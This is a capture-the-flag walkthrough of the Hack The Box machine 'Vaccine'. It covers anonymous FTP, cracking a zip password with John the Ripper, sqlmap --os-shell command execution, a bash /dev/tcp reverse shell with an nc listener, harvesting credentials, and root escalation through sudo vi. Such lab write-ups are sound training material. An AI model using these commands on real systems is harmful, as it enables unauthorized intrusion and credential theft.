# Vaccine

Task 1**Hint**

Besides SSH and HTTP, what other service is hosted on this box?

ftp

```powershell
namp -sC -sV <target IP>
```

Task 2**Hint**

This service can be configured to allow login with any password for specific username. What is that username?

anonymous

![VirtualBox_Parrot HTB_05_11_2026_13_38_48.png](Vaccine/4ea7f4a5-fd27-462d-9229-acdd02336419.png)

Task 3**Hint**

What is the name of the file downloaded over this service?

backup.zip

```powershell
ftp> ls

```

Task 4**Hint**

What script comes with the John The Ripper toolset and generates a hash from a password protected zip archive in a format to allow for cracking attempts?

zip2john

<aside>
💡

`zip2john` is a utility included with John the Ripper. It extracts password-verification data from a password-protected ZIP archive and converts it into a format John can use to test password guesses. It doesn’t crack the password by itself.

</aside>

Task 5**Hint**

What is the password for the admin user on the website?

qwerty789

<aside>
💡

```powershell
zip2john backup.zip > hashes 
cat hashes
john -wordlist=/usr/share/wordlists/rockyou.txt hashes
....741852963......
unzip backup.zip 
password:741852963
```

</aside>

![VirtualBox_Parrot HTB_05_11_2026_14_25_11.png](Vaccine/5212d782-546c-4bbf-8490-9f4799a06956.png)

<aside>
💡

```powershell
nano index.php
```

</aside>

you will see the password that encrypted by md5 so you need to use some utility to decrypt and youn will got the answer .(qwerty789)

Task 6**Hint**

What option can be passed to sqlmap to try to get command execution via the sql injection?

—os-shell

```powershell
--os-shell
```

<aside>
💡

login the admin user use password above

</aside>

```powershell
sqlmap -u "http://<targetip>/dashboard.php?search=adfdswef" --cookie="your cookie" --os-shell
```

Now you got the os shell ,that mean getting **`--os-shell`** means you have achieved **Remote Code Execution (RCE)**, allowing you to bypass the database, execute operating system commands directly on the server via a command prompt (`os-shell>`), and potentially take full control of the underlying system depending on the database service's privileges.

In this situation, we can gain a reverse shell so let us type in - - os-shell>

```powershell
bash -c "bash -i >& /dev/tcp/{your_IP}/443 0>&1"
```

and before type this you will need to type this ,for listen

```powershell
sudo nc -lkv -p 443
```

and you will get the terminal that erm… it is no completeful…you can upgrade by this 

```powershell
python3 -c 'import pty;pty.spawn("/bin/bash")'
ctrl z #挂在后台
stty #設置terminal環境 raw #關閉攔截 -echo #關閉顯示 
fg #返回前臺
export TERM=xterm #導入term裏的xterm
ls
```

![VirtualBox_Parrot HTB_05_11_2026_15_14_04.png](Vaccine/a30347c5-81c6-49ae-b4d9-5c595c607bee.png)

ohhhh before this plaease cd ../../ until /var/lib/postgressql to get user.txt as it is a flag… . And after diagram above plaease  do this because many password are save in the script:

```powershell
grep -i -R "password"
```

congratulations get password:P@s5w0rd! At the same time you can attemp to login ssh with this password 

```powershell
ssh <username>(postgres)@<target IP>
```

when login success check the sudo by 

```powershell
sudo -l
```

![VirtualBox_Parrot HTB_05_11_2026_15_34_03.png](Vaccine/b3a25db0-9e6b-4537-884f-b27ebce0e7e4.png)

the vi  is your answer for task 7 and sudo it .Now  GTFOBins is your good friend!

```powershell
sudo /bin/vi /etc......
```

you will go into vi and now do this

:set shell = /bin/sh

: shell

you will get a command prompt like this # so type whoami to make sure than id .The last one command is 

```powershell
cd /root
ls
cat root.txt
```

---

congratulations ,you got the root flag 🎉